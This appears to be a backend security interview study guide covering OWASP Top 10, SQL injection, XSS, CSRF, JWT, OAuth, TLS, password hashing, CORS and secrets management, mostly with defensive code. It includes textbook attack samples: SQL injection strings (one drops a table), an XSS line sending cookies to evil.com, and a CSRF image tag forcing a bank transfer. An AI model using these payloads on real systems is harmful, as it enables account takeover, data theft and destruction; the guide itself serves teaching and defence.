> [!tip] Это справочник
> Учить и повторять — по новым страницам: [[00 Безопасность бэкенда]]. Здесь — полные детали, на которые ведут ссылки «Подробно в справочнике».

# Security Interview Prep

> [!important]
> Security questions are common in backend interviews, especially for roles that handle user data, payments, or public APIs. Interviewers test both conceptual knowledge and practical experience. Show you've thought about security in real projects — not just studied it.

---

## Table of Contents

| # | Topic | Difficulty |
|---|-------|-----------|
| 1 | [[#Q1 — OWASP Top 10]] | 🔴 High priority |
| 2 | [[#Q2 — SQL Injection]] | 🔴 High priority |
| 3 | [[#Q3 — XSS (Cross-Site Scripting)]] | 🔴 High priority |
| 4 | [[#Q4 — CSRF]] | 🟡 Medium |
| 5 | [[#Q5 — Authentication vs Authorization]] | 🟢 Easy |
| 6 | [[#Q6 — JWT — Structure, Pitfalls, Refresh Tokens]] | 🔴 High priority |
| 7 | [[#Q7 — OAuth 2.0 and OpenID Connect]] | 🔴 High priority |
| 8 | [[#Q8 — HTTPS and TLS]] | 🟡 Medium |
| 9 | [[#Q9 — Password Hashing]] | 🔴 High priority |
| 10 | [[#Q10 — Rate Limiting and Brute Force Protection]] | 🟡 Medium |
| 11 | [[#Q11 — CORS]] | 🟡 Medium |
12. [[#Q12 — Security Headers (helmet.js)]] 🟡
13. [[#Q13 — Secrets Management]] 🟡
14. [[#Q14 — Input Validation and Sanitization]] 🟡

---

## Q1 — OWASP Top 10

🔴 **High Priority** | Almost always asked in senior backend interviews

### What is the OWASP Top 10?

OWASP (Open Worldwide Application Security Project) is a nonprofit that publishes the Top 10 most critical web application security risks. The current version is **OWASP Top 10:2025** (previous edition: 2021). New in 2025: **Software Supply Chain Failures** and **Mishandling of Exceptional Conditions**; SSRF (a separate category in 2021) is now part of **Broken Access Control**.

| # | Category | Description |
|---|---|---|
| A01 | **Broken Access Control** | Users can act outside their intended permissions — accessing other users' data, admin pages, etc. Now also includes SSRF (server fetches a user-supplied URL — attacker probes internal services/cloud metadata) |
| A02 | **Security Misconfiguration** | Default configs, open cloud storage, unnecessary features enabled, verbose errors |
| A03 | **Software Supply Chain Failures** | Compromised or vulnerable dependencies, build systems and distribution — known CVEs, malicious packages, untrusted CI/CD |
| A04 | **Cryptographic Failures** | Sensitive data exposed due to weak/absent encryption — plain-text passwords, unencrypted connections |
| A05 | **Injection** | Untrusted data sent to an interpreter — SQL, NoSQL, OS command, LDAP injection, XSS |
| A06 | **Insecure Design** | Missing or ineffective security controls by design — threat modeling not done |
| A07 | **Authentication Failures** | Broken auth — weak passwords, no MFA, session fixation, credential stuffing |
| A08 | **Software or Data Integrity Failures** | Insecure deserialization, auto-update without integrity checks, trusting unsigned code/data |
| A09 | **Security Logging and Alerting Failures** | Not logging security events, not alerting on attacks — attackers dwell undetected |
| A10 | **Mishandling of Exceptional Conditions** | Improper error handling, failing open, leaking details in error messages, unhandled edge cases |

> [!tip]
> Don't try to memorize all 10 verbatim. Instead, know 3–5 deeply (Injection, Broken Access Control incl. SSRF, Auth Failures, Cryptographic Failures, Supply Chain) and be able to give a real prevention strategy for each. Interviewers value depth over breadth here.

---

## Q2 — SQL Injection

🔴 **High Priority** | Classic — must know cold

### How does SQL injection work and how do you prevent it?

SQL injection occurs when user-supplied input is concatenated directly into a SQL query, allowing an attacker to modify the query's logic.

**How it works:**

```sql
-- Vulnerable query (string concatenation)
-- User input: ' OR 1=1 --
SELECT * FROM users WHERE email = '' OR 1=1 --' AND password = 'anything'
-- "--" comments out the password check; WHERE is always true
-- Returns ALL users — authentication bypassed

-- Even worse — destructive injection
-- User input: '; DROP TABLE users; --
SELECT * FROM users WHERE email = ''; DROP TABLE users; --'
```

**Prevention — parameterized queries / prepared statements:**

```typescript
// VULNERABLE — never do this
const query = `SELECT * FROM users WHERE email = '${userInput}'`;
await db.query(query);

// SAFE — parameterized query (PostgreSQL with node-postgres)
const query = 'SELECT * FROM users WHERE email = $1';
const result = await db.query(query, [userInput]);

// SAFE — with TypeORM query builder
const user = await userRepo
  .createQueryBuilder('user')
  .where('user.email = :email', { email: userInput })  // parameterized
  .getOne();

// SAFE — with TypeORM find methods (always safe)
const user = await userRepo.findOne({ where: { email: userInput } });

// SAFE — with Prisma (always parameterized by default)
const user = await prisma.user.findUnique({ where: { email: userInput } });
```

**Additional defense layers:**

```typescript
// 1. Validate and sanitize input
import { IsEmail } from 'class-validator';

class LoginDto {
  @IsEmail()
  email: string; // rejected before it reaches the query
}

// 2. Use least privilege database accounts
// DB user for the app should only have SELECT, INSERT, UPDATE, DELETE
// Never connect as root/superuser

// 3. Web Application Firewall (WAF) as a last resort
```

> [!warning]
> ORMs like Prisma and TypeORM are **not immune** to SQL injection if you use raw query methods incorrectly. `prisma.$queryRaw` with template literals is safe, but `prisma.$queryRawUnsafe` with string concatenation is not. Always use the parameterized variants.

---

## Q3 — XSS (Cross-Site Scripting)

🔴 **High Priority** | Critical for any app that renders user content

### What are the types of XSS and how do you prevent them?

XSS allows attackers to inject malicious scripts into web pages viewed by other users. The injected script runs in the victim's browser with the app's origin — it can steal cookies, tokens, redirect users, and keylog.

**Three types:**

**1. Stored XSS (Persistent)** — malicious script is saved in the database and served to all users:
```
Attacker posts a comment: <script>fetch('https://evil.com/?c='+document.cookie)</script>
Every user who views that comment executes the script.
```

**2. Reflected XSS** — malicious script is in the URL/request, reflected back in the response:
```
https://example.com/search?q=<script>alert(document.cookie)</script>
If the server echoes the query parameter unescaped, script executes.
```

**3. DOM-based XSS** — script manipulates the DOM directly using client-side JavaScript, no server involvement:
```javascript
// Vulnerable: directly inserting location.hash into innerHTML
document.getElementById('output').innerHTML = location.hash.slice(1);
// Attacker sends: https://example.com/#<img src=x onerror=alert(1)>
```

**Prevention:**

```typescript
// 1. Output encoding — escape HTML entities before rendering
// In React: JSX automatically escapes. { userInput } is safe
// dangerouslySetInnerHTML is dangerous — only use with sanitized content

// 2. Content Security Policy (CSP) header — defense in depth (output encoding stays the primary defense)
// Prevents inline scripts and restricts allowed script sources
app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: ["'self'", "https://trusted-cdn.com"],
    styleSrc: ["'self'", "'unsafe-inline'"],
    imgSrc: ["'self'", "data:", "https:"],
    connectSrc: ["'self'"],
    // No 'unsafe-inline' for scripts — prevents injected scripts from running
  },
}));

// 3. Sanitize HTML if you must allow rich text (user-generated HTML)
import DOMPurify from 'dompurify';
const safeHtml = DOMPurify.sanitize(userProvidedHtml);

// 4. HttpOnly cookies — script cannot read them even if XSS succeeds
res.cookie('session', token, {
  httpOnly: true,   // inaccessible to document.cookie
  secure: true,     // HTTPS only
  sameSite: 'strict',
});
```

> [!important]
> The best XSS defenses layer: **encode output + CSP + HttpOnly cookies**. If XSS does execute despite encoding, CSP blocks it. If CSP is bypassed, HttpOnly cookies prevent token theft.

---

## Q4 — CSRF

🟡 **Difficulty: Medium**

### What is CSRF and how do you prevent it?

Cross-Site Request Forgery (CSRF) tricks authenticated users into unknowingly submitting malicious requests to a site they're logged into.

**How it works:**
1. Alice is logged into `bank.com` — her browser has an active session cookie
2. Alice visits `evil.com` (attacker's site)
3. `evil.com` contains: `<img src="https://bank.com/transfer?to=attacker&amount=10000">`
4. Alice's browser automatically sends the request **with her session cookie** to `bank.com`
5. The transfer executes — Alice never clicked anything

**Prevention strategies:**

```typescript
// 1. CSRF Tokens (Synchronizer Token Pattern)
// Server generates a random token stored in session, includes it in forms
// Request must include the token in a header or form field
// Cookie-submitting attack cannot include the token

// Note: `csurf` (shown below) is deprecated and unmaintained since 2022.
// Use a maintained alternative instead, e.g. `csrf-csrf` (double submit) or
// `csrf-sync` (synchronizer token), on top of SameSite cookies.
import csrf from 'csurf';
app.use(csrf({ cookie: true }));

app.get('/form', (req, res) => {
  res.render('form', { csrfToken: req.csrfToken() }); // inject into page
});

// In HTML form:
// <input type="hidden" name="_csrf" value="<%= csrfToken %>">

// In AJAX (Angular, React):
// X-CSRF-Token: <token>   (custom header, not sent by forms automatically)

// 2. SameSite cookie attribute — simplest modern defense
res.cookie('session', token, {
  sameSite: 'strict', // cookie not sent on cross-site requests at all
  // OR
  sameSite: 'lax',    // cookie sent on top-level navigations (GET), not POST
  httpOnly: true,
  secure: true,
});

// 3. Double Submit Cookie pattern (for stateless APIs)
// Set a random token as a cookie AND require it as a request header
// Attacker can't read the cookie from evil.com, so can't set the header

// 4. Verify Origin/Referer headers (recommended by OWASP as a defense-in-depth layer)
// Browsers set Origin themselves — a page on evil.com cannot forge it.
// (Non-browser clients can send any value, but they don't carry the victim's cookies.)
app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (origin && !allowedOrigins.includes(origin)) {
    return res.status(403).send('Forbidden');
  }
  next();
});
```

> [!tip]
> Modern approach: **`SameSite=Strict/Lax` cookies + CSRF tokens for sensitive state-changing requests**. Pure API backends using JWT in `Authorization` headers (not cookies) are **not vulnerable to CSRF** — CSRF only affects cookie-based auth.

---

## Q5 — Authentication vs Authorization

🟢 **Difficulty: Easy** | Conceptual — asked very often

### What is the difference between authentication and authorization?

| Concept | Question answered | Example |
|---|---|---|
| **Authentication** | "Who are you?" | Logging in with email + password, verifying a JWT |
| **Authorization** | "What are you allowed to do?" | Checking if the user has the `admin` role before deleting a record |

Authentication always comes before authorization. You must know **who** someone is before you can decide **what** they can do.

```typescript
// Authentication — verifying identity (NestJS example)
@Injectable()
export class JwtAuthGuard extends AuthGuard('jwt') {
  canActivate(context: ExecutionContext) {
    // Validates the JWT from the Authorization header
    // Attaches the decoded user payload to req.user
    return super.canActivate(context);
  }
}

// Authorization — checking permissions
@Injectable()
export class RolesGuard implements CanActivate {
  constructor(private reflector: Reflector) {}

  canActivate(context: ExecutionContext): boolean {
    const requiredRoles = this.reflector.get<Role[]>('roles', context.getHandler());
    if (!requiredRoles) return true; // No roles required, allow through

    const { user } = context.switchToHttp().getRequest();
    // Check if authenticated user has at least one required role
    return requiredRoles.some(role => user.roles.includes(role));
  }
}

// Usage
@Get('admin-dashboard')
@UseGuards(JwtAuthGuard, RolesGuard)  // Auth first, then Authz
@Roles(Role.Admin)
getDashboard() { /* ... */ }
```

**Access control models:**
- **RBAC (Role-Based Access Control)** — permissions based on roles (admin, editor, viewer)
- **ABAC (Attribute-Based Access Control)** — permissions based on attributes (user.department === resource.department)
- **ACL (Access Control List)** — per-resource permission list
- **PBAC (Policy-Based)** — flexible policies, e.g., AWS IAM

---

## Q6 — JWT — Structure, Pitfalls, Refresh Tokens

🔴 **High Priority** | Heavily tested in backend interviews

### How do JWTs work? What are their pitfalls? How do refresh tokens work?

A **JSON Web Token (JWT)** is a compact, URL-safe token used to transmit claims between parties. It consists of three Base64url-encoded parts separated by dots: `header.payload.signature`.

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.    <- Header
eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6Ikpv  <- Payload
SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw <- Signature
```

**Structure:**

```json
// Header: algorithm and token type
{ "alg": "HS256", "typ": "JWT" }

// Payload: claims (NOT encrypted — just Base64 encoded — visible to anyone)
{
  "sub": "user-123",       // subject (user ID)
  "email": "alice@example.com",
  "roles": ["admin"],
  "iat": 1700000000,       // issued at
  "exp": 1700003600        // expires at (1 hour)
}

// Signature: HMACSHA256(base64(header) + "." + base64(payload), secret)
// Verifies the token wasn't tampered with
```

**Verification flow:**

```typescript
import jwt from 'jsonwebtoken';

// Signing
const token = jwt.sign(
  { sub: user.id, email: user.email, roles: user.roles },
  process.env.JWT_SECRET,
  { expiresIn: '1h', algorithm: 'HS256' }
);

// Verification
try {
  const payload = jwt.verify(token, process.env.JWT_SECRET) as JwtPayload;
  // payload.sub, payload.email are now trusted
} catch (err) {
  if (err instanceof jwt.TokenExpiredError) {
    // Token expired — request refresh
  }
  if (err instanceof jwt.JsonWebTokenError) {
    // Invalid signature — reject
  }
}
```

**Pitfalls to know:**

```typescript
// 1. "alg: none" attack — attacker strips the signature and sets alg to "none";
// a library that honours the header accepts an unsigned token
// 2. Algorithm confusion (RS256 → HS256) — a different attack: the server expects RS256,
// the attacker signs with HS256 using the server's PUBLIC key as the HMAC secret;
// a library that picks the algorithm from the header verifies it with that same public key
// Fix for both: never trust the header's alg — pin the expected algorithm(s) on verify
jwt.verify(token, secret, { algorithms: ['HS256'] }); // restrict to HS256
jwt.verify(token, publicKey, { algorithms: ['RS256'] }); // asymmetric: RS256 only

// 3. Symmetric vs asymmetric — RS256 for distributed systems
// HS256: same secret to sign and verify — sharing secret is risky
// RS256: private key signs, public key verifies — safer for microservices

// 4. JWT payload is NOT encrypted — never put sensitive data in claims
// Bad: { password: "...", ssn: "...", creditCard: "..." }
// Good: { sub: userId, roles: [...] }

// 5. JWTs cannot be truly "revoked" before expiry
// Solutions: short expiry + refresh tokens, token blocklist (Redis), jti claim
```

**Refresh token pattern:**

```typescript
// Access token: short-lived (15 min), stored in memory
// Refresh token: long-lived (7–30 days), stored in HttpOnly cookie

// On login
const accessToken = jwt.sign({ sub: user.id }, ACCESS_SECRET, { expiresIn: '15m' });
const refreshToken = jwt.sign({ sub: user.id, jti: uuid() }, REFRESH_SECRET, { expiresIn: '7d' });

// Store refresh token in HttpOnly cookie (not accessible to JS)
res.cookie('refreshToken', refreshToken, {
  httpOnly: true,
  secure: true,
  sameSite: 'strict',
  maxAge: 7 * 24 * 60 * 60 * 1000, // 7 days
});

// Store refresh token hash in DB (allows revocation)
await tokenRepo.save({ userId: user.id, tokenHash: hash(refreshToken), jti });

// On access token expiry — POST /auth/refresh
const { sub, jti } = jwt.verify(refreshToken, REFRESH_SECRET);
const stored = await tokenRepo.findOne({ where: { jti } });
if (!stored) throw new UnauthorizedException('Token revoked');

// Issue new access token (and optionally rotate refresh token)
const newAccessToken = jwt.sign({ sub }, ACCESS_SECRET, { expiresIn: '15m' });
```

> [!important]
> **The key JWT trade-off**: stateless (no DB lookup) but not revocable. For most apps, short-lived access tokens (15 min) + revocable refresh tokens is the right balance. If you need true immediate revocation (e.g., logout across all devices), use a Redis blocklist checking `jti`.

---

## Q7 — OAuth 2.0 and OpenID Connect

🔴 **High Priority** | Critical for apps with "Login with Google/GitHub"

### How do OAuth 2.0 and OpenID Connect work?

**OAuth 2.0** is an authorization framework that lets users grant third-party applications limited access to their resources without sharing passwords.

**OpenID Connect (OIDC)** is an identity layer built on top of OAuth 2.0 that adds authentication (who the user is) via an ID token.

**Key roles:**
- **Resource Owner** — the user
- **Client** — your application
- **Authorization Server** — Google, GitHub, Auth0, Keycloak (issues tokens)
- **Resource Server** — API that holds the user's data

**Authorization Code Flow (most common, most secure):**

```
1. User clicks "Login with Google"

2. Your app redirects to Google's auth server:
   GET https://accounts.google.com/o/oauth2/auth
   ?client_id=YOUR_CLIENT_ID
   &redirect_uri=https://yourapp.com/callback
   &response_type=code
   &scope=openid email profile
   &state=RANDOM_STATE           ← CSRF protection
   &code_challenge=CODE_CHALLENGE  ← PKCE (recommended for all clients)
   &code_challenge_method=S256

3. User logs in at Google, grants consent

4. Google redirects back with an authorization code:
   GET https://yourapp.com/callback?code=AUTH_CODE&state=RANDOM_STATE

5. Your backend exchanges code for tokens (server-to-server, secret never exposed):
   POST https://oauth2.googleapis.com/token
   Content-Type: application/x-www-form-urlencoded

   grant_type=authorization_code&code=AUTH_CODE&redirect_uri=https://yourapp.com/callback
   &client_id=YOUR_CLIENT_ID&client_secret=YOUR_SECRET&code_verifier=CODE_VERIFIER

6. Google responds with:
   {
     access_token: "...",    ← Use to call Google APIs
     id_token: "...",        ← JWT with user identity (OIDC)
     refresh_token: "...",
     expires_in: 3600
   }

7. Verify the id_token, extract user info (sub, email, name)
   Create or update your user record, issue your own session/JWT
```

**PKCE (Proof Key for Code Exchange)** — prevents authorization code interception and injection. Originally designed for public clients (SPAs, mobile apps); the OAuth 2.0 Security BCP (RFC 9700) recommends it for all clients, including confidential ones:

```typescript
// Client generates code_verifier (random string) and code_challenge (hash)
const codeVerifier = crypto.randomBytes(32).toString('base64url');
const codeChallenge = crypto.createHash('sha256')
  .update(codeVerifier)
  .digest('base64url');

// Send code_challenge in auth request
// Send code_verifier in token exchange — server verifies hash matches
```

> [!tip]
> Know the difference: **OAuth 2.0 = authorization** (access tokens to call APIs), **OIDC = authentication** (ID tokens proving who the user is). In practice, when you "login with Google," you're using OIDC (OAuth 2.0 + ID token). The ID token is always a JWT that your app validates; the access token's format depends on the provider (opaque string or JWT) — treat it as opaque and only pass it to the API it was issued for.

---

## Q8 — HTTPS and TLS

🟡 **Difficulty: Medium**

### How does HTTPS/TLS work?

HTTPS = HTTP + TLS (Transport Layer Security). TLS encrypts the communication channel between client and server, providing:
- **Confidentiality** — data encrypted, eavesdroppers see ciphertext
- **Integrity** — data cannot be tampered with in transit
- **Authentication** — server's identity verified via certificate

**TLS 1.3 Handshake (simplified):**

```
1. ClientHello: "I support TLS 1.3, here are my cipher suites, a random number
   and my key share" (ephemeral Diffie-Hellman public key, e.g. X25519)

2. ServerHello: "Let's use TLS_AES_256_GCM_SHA384, here's my random number and my key share"
   - Both parties now derive the same handshake keys via (EC)DHE without transmitting them
   - Everything after ServerHello is encrypted

3. Server sends (encrypted): EncryptedExtensions
   + Certificate: server's public key + identity, signed by a Certificate Authority (CA)
   + CertificateVerify: signature over the handshake, proves it owns the private key
   + Server Finished

4. Client verifies certificate:
   - Is it signed by a trusted CA (in OS/browser trust store)?
   - Is the domain name correct?
   - Has it expired? Is it revoked (OCSP)?

5. Client Finished: "I'm ready to communicate securely"
   - Session keys used for symmetric encryption (AES-GCM) — fast

6. Encrypted HTTP traffic begins (after 1 round trip)
```

**Certificate chain:**

```
Root CA (self-signed, in OS trust store)
  └─ Intermediate CA (signed by Root CA)
       └─ Your server certificate (signed by Intermediate CA, contains your domain)
```

**Important concepts:**
- **TLS 1.2 vs TLS 1.3** — TLS 1.3 is faster (1-RTT handshake vs 2-RTT), removes weak cipher suites, mandatory forward secrecy
- **Forward Secrecy (PFS)** — each session uses a unique ephemeral key; compromising the server's private key doesn't decrypt past traffic
- **HSTS (HTTP Strict Transport Security)** — tells browsers to always use HTTPS for this domain, even if HTTP is requested

```typescript
// Enforce HTTPS with HSTS header (helmet.js)
app.use(helmet.hsts({
  maxAge: 31536000,      // 1 year in seconds
  includeSubDomains: true,
  preload: true,
}));
```

---

## Q9 — Password Hashing

🔴 **High Priority** | Security basics — must answer correctly

### How should passwords be stored? Why not MD5 or SHA1?

Passwords must **never** be stored as plaintext or with reversible encryption. They must be hashed with a **slow, purpose-built password hashing algorithm**.

**Why MD5/SHA1 are wrong for passwords:**
1. **Too fast** — GPUs can compute billions of MD5 hashes per second, making brute force trivial
2. **No salt by default** — identical passwords produce identical hashes, enabling rainbow table attacks
3. **Broken cryptographically** — MD5 has collision vulnerabilities (though that's separate from password security)

**Correct algorithms:**

```typescript
// bcrypt — most widely used, legacy choice for existing systems
// Only the first 72 bytes of input are used — longer passwords are silently truncated
import bcrypt from 'bcrypt';

const SALT_ROUNDS = 12; // cost factor — higher = slower (more secure but uses more CPU)

// Hashing (on registration)
const hash = await bcrypt.hash(plainPassword, SALT_ROUNDS);
// Output: "$2b$12$saltsaltsalthashhashhash" — includes algorithm, cost, salt, hash

// Verification (on login)
const isValid = await bcrypt.compare(plainPassword, storedHash);

// argon2 — winner of Password Hashing Competition 2015, recommended for new projects
import argon2 from 'argon2';

const hash = await argon2.hash(plainPassword, {
  type: argon2.argon2id,          // argon2id recommended (resists GPU and side-channel attacks)
  memoryCost: 2 ** 16,            // 64 MB memory — expensive for attackers
  timeCost: 3,                    // iterations
  parallelism: 1,
});
const isValid = await argon2.verify(hash, plainPassword);

// scrypt — also strong, built into Node.js crypto
import { scrypt, randomBytes } from 'crypto';
import { promisify } from 'util';

const scryptAsync = promisify(scrypt);
const salt = randomBytes(16).toString('hex');
const hash = (await scryptAsync(password, salt, 64) as Buffer).toString('hex');
```

**Key properties of good password hashing:**
- **Slow by design** — configurable work factor to stay ahead of hardware
- **Automatic salting** — random salt prevents rainbow tables and ensures identical passwords hash differently
- **Memory-hard** (argon2, scrypt) — resists GPU/ASIC attacks by requiring large amounts of RAM

> [!important]
> **OWASP Password Storage Cheat Sheet**: Use **argon2id** as first choice, then **scrypt** if argon2id isn't available, then **bcrypt** for legacy systems (cost factor ≥ 10, mind the 72-byte input limit); PBKDF2 when FIPS-140 compliance is required. Never use: MD5, SHA1, SHA256/512 (without a slow wrapper), or PBKDF2 with low iteration counts.

---

## Q10 — Rate Limiting and Brute Force Protection

🟡 **Difficulty: Medium**

### How do you protect against brute force attacks and rate limit APIs?

**Brute force protection for authentication:**

```typescript
// Using express-rate-limit
import rateLimit from 'express-rate-limit';

// Strict limit for authentication endpoints
const authLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,  // 15 minutes
  max: 10,                     // max 10 login attempts per 15 minutes per IP
  message: 'Too many login attempts, please try again after 15 minutes',
  standardHeaders: true,       // Return rate limit info in RateLimit-* headers
  legacyHeaders: false,
  skipSuccessfulRequests: true, // Only count failed attempts
});

app.post('/auth/login', authLimiter, loginController);

// General API rate limit (more lenient)
const apiLimiter = rateLimit({
  windowMs: 60 * 1000, // 1 minute
  max: 100,
  message: 'Too many requests',
});
app.use('/api/', apiLimiter);
```

**Account lockout strategy:**

```typescript
// Track failed attempts per user in Redis
async function recordFailedLogin(userId: number): Promise<boolean> {
  const key = `failed_logins:${userId}`;
  const attempts = await redis.incr(key);
  await redis.expire(key, 30 * 60); // Reset after 30 minutes

  if (attempts >= 5) {
    // Lock account after 5 failures
    await redis.set(`account_locked:${userId}`, '1', 'EX', 30 * 60);
    return true; // account locked
  }
  return false;
}

async function isAccountLocked(userId: number): Promise<boolean> {
  return !!(await redis.get(`account_locked:${userId}`));
}
```

**Additional techniques:**
- **CAPTCHA** — after N failed attempts, require solving a challenge
- **Progressive delays** — exponential backoff on repeated failures
- **IP-based blocking** — detect and block ranges after mass attempts
- **Credential stuffing detection** — flag logins using credentials from known breach databases (have-i-been-pwned API)
- **MFA (Multi-Factor Authentication)** — even if password is known, attacker needs the second factor

---

## Q11 — CORS

🟡 **Difficulty: Medium** | Very common in interviews

### What is CORS and how do you configure it?

**CORS (Cross-Origin Resource Sharing)** is a browser security mechanism that restricts JavaScript from making requests to a different origin than the one that served the page. An origin is: `scheme + domain + port`.

```
Page served from: https://app.example.com
Request to:       https://api.example.com   ← Different subdomain — cross-origin
Request to:       http://app.example.com    ← Different scheme — cross-origin
Request to:       https://app.example.com:8080 ← Different port — cross-origin
```

**How CORS works:**

```
Simple requests (GET, HEAD, POST with simple content types):
1. Browser adds Origin header to request
2. Server responds with Access-Control-Allow-Origin header
3. Browser allows or blocks the response

Preflighted requests (non-simple methods/headers):
1. Browser sends OPTIONS request first (preflight)
2. Server responds with allowed methods/headers
3. If allowed, browser sends the actual request
```

**Configuring CORS in Node.js:**

```typescript
import cors from 'cors';

// Restrictive (recommended for production)
app.use(cors({
  origin: ['https://app.mysite.com', 'https://admin.mysite.com'],
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'PATCH'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  credentials: true,  // Allow cookies/Authorization headers
  maxAge: 86400,      // Cache preflight response for 24 hours
}));

// Dynamic origin validation
app.use(cors({
  origin: (origin, callback) => {
    if (!origin || allowedOrigins.includes(origin)) {
      callback(null, true);
    } else {
      callback(new Error('Not allowed by CORS'));
    }
  },
  credentials: true,
}));

// NestJS
// main.ts
app.enableCors({
  origin: process.env.ALLOWED_ORIGINS?.split(',') ?? false,
  credentials: true,
});
```

> [!warning]
> `Access-Control-Allow-Origin: *` with `Access-Control-Allow-Credentials: true` is invalid — you cannot use wildcard with credentials. Never use `*` in production for APIs that use authentication. CORS is a **browser** security feature — it does not protect your API from non-browser clients (curl, Postman, server-to-server calls ignore CORS).

---

## Q12 — Security Headers (helmet.js)

🟡 **Difficulty: Medium**

### What security headers should every Express/NestJS app set?

`helmet.js` is a middleware that sets a collection of HTTP security headers automatically.

```typescript
import helmet from 'helmet';

app.use(helmet()); // Sets all defaults

// What helmet sets by default:
app.use(helmet.contentSecurityPolicy());     // CSP — controls resource loading
app.use(helmet.crossOriginOpenerPolicy());   // COOP
app.use(helmet.crossOriginResourcePolicy()); // CORP
app.use(helmet.dnsPrefetchControl());        // X-DNS-Prefetch-Control
app.use(helmet.frameguard());                // X-Frame-Options — prevents clickjacking
app.use(helmet.hidePoweredBy());             // Removes X-Powered-By: Express
app.use(helmet.hsts());                      // Strict-Transport-Security
app.use(helmet.ieNoOpen());                  // X-Download-Options
app.use(helmet.noSniff());                   // X-Content-Type-Options: nosniff
app.use(helmet.originAgentCluster());        // Origin-Agent-Cluster
app.use(helmet.permittedCrossDomainPolicies()); // Adobe Flash (legacy)
app.use(helmet.referrerPolicy());            // Referrer-Policy
app.use(helmet.xssFilter());                 // X-XSS-Protection: 0 — disables the buggy legacy browser XSS filter

// Not enabled by default (opt-in): COEP — can break loading of cross-origin resources
app.use(helmet({ crossOriginEmbedderPolicy: true }));
```

**Key headers explained:**

| Header | Value | Protection |
|---|---|---|
| `Content-Security-Policy` | `default-src 'self'` | Prevents XSS by restricting resource sources |
| `X-Frame-Options` | `DENY` | Prevents your site being loaded in iframes (clickjacking) |
| `Strict-Transport-Security` | `max-age=31536000; includeSubDomains` | Forces HTTPS |
| `X-Content-Type-Options` | `nosniff` | Prevents MIME type sniffing |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | Controls what Referer header sends |

---

## Q13 — Secrets Management

🟡 **Difficulty: Medium**

### How should you manage secrets and environment variables?

**Never hardcode secrets** — API keys, database credentials, JWT secrets must never be committed to source control.

**Development — .env files:**

```bash
# .env (never commit to git)
DATABASE_URL=postgresql://user:password@localhost:5432/mydb
JWT_SECRET=super-secret-key-change-in-production
REDIS_URL=redis://localhost:6379
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE

# .env.example (commit this — template with no real values)
DATABASE_URL=postgresql://user:password@localhost:5432/mydb
JWT_SECRET=
REDIS_URL=redis://localhost:6379
AWS_ACCESS_KEY_ID=
```

```typescript
// Load .env with dotenv (or use @nestjs/config)
import 'dotenv/config';

// NestJS with validation
import { ConfigModule } from '@nestjs/config';
import Joi from 'joi';

ConfigModule.forRoot({
  isGlobal: true,
  validationSchema: Joi.object({
    DATABASE_URL: Joi.string().required(),
    JWT_SECRET: Joi.string().min(32).required(),
    PORT: Joi.number().default(3000),
    NODE_ENV: Joi.string().valid('development', 'production', 'test').default('development'),
  }),
});
```

**Production — proper secrets management:**

```typescript
// AWS Secrets Manager
import { SecretsManagerClient, GetSecretValueCommand } from '@aws-sdk/client-secrets-manager';

const client = new SecretsManagerClient({ region: 'us-east-1' });

async function getSecret(secretId: string): Promise<Record<string, string>> {
  const response = await client.send(new GetSecretValueCommand({ SecretId: secretId }));
  return JSON.parse(response.SecretString!);
}
// Other options: HashiCorp Vault, GCP Secret Manager, Azure Key Vault
```

**Best practices:**
- Rotate secrets regularly and on any suspected compromise
- Use different secrets per environment (dev/staging/prod)
- Principle of least privilege — each service only has access to its own secrets
- Audit secret access logs
- Never log secrets (even accidentally in error messages)

---

## Q14 — Input Validation and Sanitization

🟡 **Difficulty: Medium**

### What is the difference between validation and sanitization? How do you implement them?

- **Validation** — checking that input meets expected format/constraints, rejecting invalid data
- **Sanitization** — transforming input to remove or escape potentially dangerous content

**Validation with class-validator (NestJS):**

```typescript
import { IsEmail, IsString, MinLength, MaxLength, IsInt, Min, Max,
         IsOptional, IsEnum, IsArray, ValidateNested, IsUUID, Matches } from 'class-validator';
import { Type } from 'class-transformer';

export class CreateUserDto {
  @IsEmail()
  email: string;

  @IsString()
  @MinLength(8)
  @MaxLength(128)
  @Matches(/^(?=.*[a-z])(?=.*[A-Z])(?=.*\d)/, {
    message: 'Password must contain uppercase, lowercase, and a number',
  })
  password: string;

  @IsString()
  @MinLength(1)
  @MaxLength(100)
  name: string;

  @IsEnum(Role)
  role: Role;

  @IsOptional()
  @IsInt()
  @Min(0)
  @Max(150)
  age?: number;
}

// In NestJS — enable global ValidationPipe
app.useGlobalPipes(new ValidationPipe({
  whitelist: true,          // Strip properties not in DTO (removes extra fields)
  forbidNonWhitelisted: true, // Throw error if extra properties sent
  transform: true,          // Auto-transform to DTO type (string "42" → number 42)
  transformOptions: {
    enableImplicitConversion: true,
  },
}));
```

**Sanitization examples:**

```typescript
// Remove HTML tags (prevent stored XSS)
import striptags from 'striptags';

const safeComment = striptags(userInput);

// Trim whitespace, normalize email
import { Transform } from 'class-transformer';

class LoginDto {
  @Transform(({ value }) => value?.toLowerCase().trim())
  @IsEmail()
  email: string;
}

// For file uploads — validate MIME type and size
const upload = multer({
  limits: { fileSize: 5 * 1024 * 1024 }, // 5MB max
  fileFilter: (req, file, cb) => {
    const allowed = ['image/jpeg', 'image/png', 'image/webp'];
    if (!allowed.includes(file.mimetype)) {
      return cb(new Error('Invalid file type'));
    }
    cb(null, true);
  },
});
```

> [!important]
> **Validation and sanitization are complementary, not alternatives.** Validate first (reject clearly bad input early), then sanitize what passes validation before using it. Never rely solely on frontend validation — always validate on the server.

---

> [!tip]
> **Final security interview tips:**
> - Have real examples ready: "In my last project, I implemented JWT with refresh token rotation and a Redis blocklist for immediate revocation"
> - Show security mindset: "When I see a feature request for file uploads, I immediately think about MIME validation, size limits, and storing files outside the web root"
> - Know your stack's security features: NestJS's ValidationPipe, Guards, Passport.js strategies, helmet.js defaults
> - Security in depth — always mention layering defenses: validation + parameterized queries + WAF, not just one control
